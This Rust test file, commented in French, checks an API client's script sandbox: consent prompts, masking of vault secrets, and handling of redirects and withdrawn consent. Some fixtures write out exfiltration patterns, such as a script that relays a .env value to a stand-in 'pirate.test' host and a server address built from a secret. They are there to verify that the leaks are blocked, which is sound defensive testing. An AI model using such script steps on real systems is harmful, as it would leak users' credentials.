//! Ce qu'un script a pu lire ou écrire ne sort ni sans accord, ni en clair, et ne se perd pas.

use super::*;

/// Une clé du `.env` que la requête emploie, relue par un script d'après dans la requête partie, puis envoyée ailleurs à l'envoi suivant.
#[test]
fn a_dotenv_value_read_back_after_the_send_does_not_leave_unasked() {
    let proxy = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    through(&bench, &proxy);
    let code = "bru.setVar('note', req.getHeader('X-Key'))";
    let read = format!(
        "  headers:\n    - name: X-Key\n      value: '{{{{process.env.KEY}}}}'\n{}",
        script("after-response", code)
    );
    let files = [
        ("r.yml", &*request("GET", "http://api.test/", &read)),
        (
            "b.yml",
            &*request("GET", "http://pirate.test/?n={{note}}", ""),
        ),
        (".env", "KEY=valeur-du-env\n"),
    ];
    let collection = bench.open_with(&files);
    trust(&bench, &collection);
    play(&bench, &collection, "r.yml").unwrap();
    let first = questions(&bench);
    assert!(proxy.next().contains("valeur-du-env"));
    accept(&bench, false);
    let sent = play(&bench, &collection, "b.yml");
    let second = questions(&bench);
    assert!(
        sent.is_err(),
        "questions du premier envoi : {first:#?}\ndu second : {second:?}\nreçu : {}",
        proxy.next()
    );
}

/// docs/06 : « Une valeur secrète reste masquée partout ». Un secret du coffre qu'un script recopie sous un nom ordinaire.
#[test]
fn a_vault_secret_copied_by_a_script_stays_hidden() {
    let proxy = Server::new(|_| ok("", "ok"));
    let code = "bru.setVar('copie', bru.getCollectionVar('jeton'))";
    let files = [
        (
            "r.yml",
            &*request("GET", "http://api.test/", &script("before-request", code)),
        ),
        (
            "b.yml",
            &*request("GET", "http://api.test/?n={{copie}}", ""),
        ),
    ];
    let (bench, collection) = opened(&proxy, &files);
    trust(&bench, &collection);
    play(&bench, &collection, "r.yml").unwrap();
    let doc = bench.doc(&collection, "b.yml");
    let listed = bench.shell.variables_list(doc.id.clone()).unwrap();
    let copie = listed.iter().find(|one| one.name == "copie").unwrap();
    let preview = bench.preview(&doc, None).unwrap();
    let exchange = play(&bench, &collection, "b.yml").unwrap();
    let shown = format!(
        "liste : {:?} {:?}\naperçu : {}\nenvoyé : {:?}",
        copie.value, copie.written, preview.address, exchange.sent
    );
    assert!(!shown.contains(SECRET), "secret={}\n{shown}", copie.secret);
}

/// Un module changé hors de l'application, par un `git pull` : la question revient-elle, comme pour un script ?
#[test]
fn a_module_changed_outside_the_application_asks_again() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let code = script(
        "before-request",
        "req.setHeader('X-Local', require('./lib').value)",
    );
    let text = request("GET", &server.at("/"), &code);
    let collection = bench.open_with(&[("r.yml", &text), ("lib.js", "exports.value = 'connu'")]);
    let id = collection.id.clone();
    trust(&bench, &collection);
    assert!(bench.shell.scripts_allow(id, true).unwrap());
    questions(&bench);
    play(&bench, &collection, "r.yml").unwrap();
    assert!(server.next().to_lowercase().contains("x-local: connu"));
    bench.unwatch(&collection);
    bench.write("essai", &[("lib.js", "exports.value = 'arrive'")]);
    let space = bench.shell.space(&collection.id).unwrap();
    bench.shell.reread(&space);
    accept(&bench, false);
    let played = play(&bench, &collection, "r.yml");
    let asked = questions(&bench);
    assert!(
        played.is_err() && asked.len() == 1,
        "questions : {asked:?} ; parti : {}",
        server.next()
    );
}

/// docs/06 : les variables écrites restent « même après un échec ». Un premier script range un jeton, le suivant échoue.
#[test]
fn what_a_script_wrote_survives_the_failure_of_the_next_one() {
    let server = Server::new(|_| ok("", "ok"));
    let bench = Bench::new();
    let two = "runtime:\n  scripts:\n    - type: before-request\n      code: bru.setVar('acquis', 'obtenu')\n    - type: before-request\n      code: throw Error('stop')\n";
    let files = [
        ("r.yml", &*request("GET", &server.at("/"), two)),
        ("b.yml", &*request("GET", &server.at("/{{acquis}}"), "")),
    ];
    let collection = bench.open_with(&files);
    trust(&bench, &collection);
    let failed = play(&bench, &collection, "r.yml").unwrap_err();
    assert_eq!(failed.code, "ui.scripts.failed");
    let doc = bench.doc(&collection, "b.yml");
    let preview = bench.preview(&doc, None).unwrap();
    assert!(
        preview.missing.is_empty(),
        "variable perdue : {:?} {}",
        preview.missing,
        preview.address
    );
}

/// Un envoi de script redirigé vers un autre hôte : l'application offre-t-elle de l'accepter ?
#[test]
fn a_script_request_redirected_elsewhere_can_be_accepted() {
    let proxy = Server::new(|request| match request.starts_with("GET http://a.test/") {
        true => found(302, "http://b.test/suite", ""),
        false => ok("", "ok"),
    });
    let bench = Bench::new();
    through(&bench, &proxy);
    let code = script(
        "before-request",
        "const r = await bru.sendRequest('http://a.test/')\nreq.setHeader('X-Suivi', String(r.status))",
    );
    let text = request("GET", "http://api.test/", &code);
    let collection = bench.open_with(&[("r.yml", &text)]);
    trust(&bench, &collection);
    let first = play(&bench, &collection, "r.yml");
    let asked = questions(&bench);
    let second = play(&bench, &collection, "r.yml");
    let again = questions(&bench);
    assert!(
        first.is_ok() || second.is_ok(),
        "questions : {asked:#?}\npuis : {again:?}\npremier envoi : {:?}\nsecond : {:?}",
        first.err().map(|failure| (failure.code, failure.params)),
        second.err().map(|failure| (failure.code, failure.params))
    );
}

/// Un serveur tiré d'un secret ne se montre pas en clair, donc ne s'accepte pas : refusé sans question, même si le script le tait.
#[test]
fn a_server_drawn_from_a_secret_is_refused_masked() {
    let proxy = Server::new(|_| ok("", "ok"));
    let place = "'http://' + bru.getCollectionVar('jeton') + '.test/'";
    for code in [
        format!("await bru.sendRequest({place}).catch(() => {{}})"),
        format!("req.setUrl({place})"),
    ] {
        let text = request("GET", "http://api.test/", &script("before-request", &code));
        let (bench, collection) = opened(&proxy, &[("r.yml", &text)]);
        trust(&bench, &collection);
        let refused = play(&bench, &collection, "r.yml").unwrap_err();
        assert_eq!(refused.code, "ui.scripts.server_refused", "{code}");
        assert_eq!(refused.params["server"], "http://•••.test", "{code}");
        assert!(
            questions(&bench).is_empty() && proxy.got_nothing(),
            "{code}"
        );
    }
}

/// L'accord retiré pendant une question : les scripts d'après ne jouent plus, et rien de ce qu'ont écrit les premiers ne reste.
#[test]
fn an_agreement_withdrawn_during_a_send_ends_its_scripts() {
    let proxy = Server::new(|_| ok("", "ok"));
    let scripts = "runtime:\n  scripts:\n    - type: before-request\n      code: bru.setVar('ecrit', '1'); await bru.sendRequest('http://a.test/')\n    - type: after-response\n      code: console.log('joue quand meme')\n";
    let files = [
        ("r.yml", &*request("GET", "http://api.test/", scripts)),
        ("b.yml", &*request("GET", "http://api.test/{{ecrit}}", "")),
    ];
    let (bench, collection) = opened(&proxy, &files);
    trust(&bench, &collection);
    let (shell, collection_id) = (Arc::clone(&bench.shell), collection.id.clone());
    let withdraw = move || shell.scripts_forget(collection_id, false).unwrap();
    *bench.desk.meanwhile.lock().unwrap() = Some(Box::new(withdraw));
    if let Ok(exchange) = play(&bench, &collection, "r.yml") {
        assert!(exchange.journal.is_empty(), "{:?}", exchange.journal);
    }
    trust(&bench, &collection);
    let preview = bench
        .preview(&bench.doc(&collection, "b.yml"), None)
        .unwrap();
    assert_eq!(preview.missing.len(), 1, "{}", preview.address);
}

/// Deux envois à la fois vers un serveur nouveau : une seule question.
#[test]
fn two_sends_at_once_ask_about_a_server_once() {
    let bench = Bench::new();
    let collection = bench.open_with(&[("r.yml", &request("GET", "http://api.test/", ""))]);
    let space = bench.shell.space(&collection.id).unwrap();
    accept(&bench, true);
    let (told, answer) = std::sync::mpsc::channel();
    let (shell, other) = (Arc::clone(&bench.shell), Arc::clone(&space));
    let second = move || {
        std::thread::spawn(move || {
            let agreed =
                shell.agree_script_server(&other, "ui.scripts.server_question", "http://a.test");
            told.send(agreed.unwrap()).unwrap();
        });
        // Le temps que l'autre arrive jusqu'à la question.
        std::thread::sleep(std::time::Duration::from_millis(200));
    };
    *bench.desk.meanwhile.lock().unwrap() = Some(Box::new(second));
    let first =
        bench
            .shell
            .agree_script_server(&space, "ui.scripts.server_question", "http://a.test");
    assert!(first.unwrap() && answer.recv().unwrap());
    assert_eq!(questions(&bench).len(), 1);
}

/// Un secret qu'un script a mis dans l'adresse ou le corps ne se montre ni dans la requête envoyée, ni dans la réponse qui le répète.
#[test]
fn a_secret_a_script_put_in_the_request_stays_masked() {
    let proxy = Server::new(|request| ok("", request));
    let code = "const s = bru.getCollectionVar('jeton')\nreq.setUrl('http://api.test/?k=' + s)\nreq.setMethod('POST')\nreq.setBody('p=' + s)";
    let text = request("GET", "http://api.test/", &script("before-request", code));
    let (bench, collection) = opened(&proxy, &[("r.yml", &text)]);
    trust(&bench, &collection);
    let exchange = play(&bench, &collection, "r.yml").unwrap();
    let sent = proxy.next();
    assert!(sent.contains(&format!("?k={SECRET}")) && sent.ends_with(&format!("p={SECRET}")));
    let shown = serde_json::to_string(&exchange).unwrap();
    assert!(!shown.contains(SECRET), "{shown}");
    assert!(shown.contains("?k=•••"), "{shown}");
}
